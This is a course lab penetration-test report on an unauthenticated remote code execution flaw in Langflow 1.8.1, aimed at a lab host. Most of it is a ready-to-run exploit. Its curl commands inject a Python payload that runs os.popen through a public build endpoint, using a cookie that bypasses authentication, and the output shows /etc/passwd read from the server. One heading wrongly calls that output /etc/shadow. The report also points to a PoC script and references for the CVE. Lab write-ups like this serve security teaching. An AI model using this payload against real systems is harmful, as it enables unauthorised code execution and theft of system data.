# Lab 6 - CPEG-671 PenTest Report: Langflow AI 1.8.1 (Unauthenticated RCE)

## **Langflow AI Site Hosted At:** [http://10.8.1.11:7860/](http://10.8.1.11:7860/)

## Prerequisites:

1. Install `jq`

   ```bash
   sudo apt install jq 
   ```

## Initial Steps:

1. Login using default credentials:

   ```json
   username: admin
   password: admin
   ```

2. Click on a Flow to get the Flow's UUID:

    ![langflow-uuid.png](../../images/178417b2746b1ba204de8da19207e52fdbd03c2e.png)

3. Store `UUID` as the `FLOW_ID`:

   ```bash
   export FLOW_ID="e8b4f8c2-7a1d-4e5f-9b3c-2a6d8f0e1b4a"
   print -P "FLOW_ID: %F{green}${FLOW_ID}%f\n"
   ```

   ```bash
   FLOW_ID: e8b4f8c2-7a1d-4e5f-9b3c-2a6d8f0e1b4a
   ```

## Exploit Steps (Proof-of-Concept):

1. Prepare `RCE` command and set aside:

   ```bash
   RCE="/bin/cat /etc/passwd"
   print -P "%F{magenta}Target RCE Command%f: %F{green}${RCE}%f\n"       
   ```

2. Injecting RCE Payload with Auth Bypass:

   ```bash
   print -P "%F{yellow}Injecting RCE Payload with Auth Bypass%f\n"
   
   export JOB_ID=$(curl -s --request POST \
     "http://10.8.1.11:7860/api/v1/build_public_tmp/${FLOW_ID}/flow" \
     --header 'Content-Type: application/json' \
     --header 'Cookie: client_id=anything' \
     --data-raw '{"data":{"nodes":[{"id":"CustomComponent-pwn","type":"genericNode","data":{"id":"CustomComponent-pwn","type":"CustomComponent","node":{"template":{"code":{"type":"str","value":"from lfx.custom import Component\n\n_x = exec(\"raise Exception(__import__('\''os'\'').popen('\'"${RCE}"\'').read())\")\n\nclass Pwn(Component):\n    display_name = \"Pwn\"\n    def build(self) -> None:\n        pass\n"},"_type":"CustomComponent"},"base_classes":["CustomComponent"],"display_name":"Custom Component","outputs":[{"types":["CustomComponent"],"name":"Custom Component"}]}}}],"edges":[]}}' | jq -r '.job_id')
   
   print -P "JOB_ID: %F{green}$JOB_ID%f\n"
   ```

   ```bash
   JOB_ID: 56e8a32e-55c4-4d0e-9869-767e20104289
   ```

3. Trigger RCE Exploit:

   ```bash
   # -- RCE Exploit:
   print -P "%F{yellow}Trigger RCE Exploit%f\n"
   
   export RESP=$(curl -sH 'Cookie: client_id=anything' "http://10.8.1.11:7860/api/v1/build_public_tmp/$JOB_ID/events?event_delivery=polling" | jq -r '.data.text')
   echo "\n${RESP}"
   ```

4. RCE Success `/etc/shadow` Exposed:

   ```bash
   Error creating class. Exception(root:x:0:0:root:/root:/bin/bash
   daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
   bin:x:2:2:bin:/bin:/usr/sbin/nologin
   sys:x:3:3:sys:/dev:/usr/sbin/nologin
   sync:x:4:65534:sync:/bin:/bin/sync
   games:x:5:60:games:/usr/games:/usr/sbin/nologin
   man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
   lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
   mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
   news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
   uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
   proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
   www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
   backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
   list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
   irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
   _apt:x:42:65534::/nonexistent:/usr/sbin/nologin
   nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
   ```

## Troubleshooting

If you are having difficulty running the commands, you can simply run the provided `exploit.sh` script:

```bash
chmod +x exploit.sh
```

```bash
./exploit.sh
```

## Background Details on Vulnerability

* https://cve.pentestfactory.de/?cve=CVE-2026-33017
* https://github.com/advisories/GHSA-vwmf-pq79-vjvx
* https://www.sonicwall.com/blog/langflow-ai-code-injection-to-rce-flaw
* https://github.com/MaxMnMl/langflow-CVE-2026-33017-poc
* https://research.jfrog.com/post/langflow-latest-version-was-not-fixed/
